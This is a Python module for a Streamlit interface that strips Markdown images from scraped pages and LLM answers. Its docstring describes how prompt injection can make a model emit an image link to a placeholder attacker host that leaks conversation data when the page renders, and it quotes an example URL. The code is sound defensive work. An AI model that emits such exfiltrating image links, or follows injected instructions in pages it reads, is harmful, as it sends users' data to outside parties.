"""Make untrusted text safe to show as Markdown in the UI.

Scraped pages, documents and LLM answers (which can be steered by prompt injection in those pages) are
rendered with st.markdown. A Markdown image there, e.g. ![x](https://attacker.example/p.png?d=...), would
make the analyst's browser fetch that URL the moment the answer is shown: it tells the target someone is
looking at them (breaking the tool's passive stance) and is a known channel for leaking data out of an
LLM conversation. Images are turned into plain text; links stay, since they need a deliberate click.
Raw HTML is already escaped by Streamlit (unsafe_allow_html is never used).
"""

from __future__ import annotations

import re

# inline ![alt](url "title") and reference-style ![alt][ref] / ![alt][] images
_IMAGE = re.compile(r"!\[([^\]\n]{0,200})\]\s?(\([^)\n]*\)|\[[^\]\n]*\])")


def safe_md(text) -> str:
    """`text` with every Markdown image replaced by '[image removed: alt]' so nothing loads by itself."""
    if text is None:
        return ""
    return _IMAGE.sub(lambda m: f"[image removed: {m.group(1).strip() or 'no description'}]", str(text))
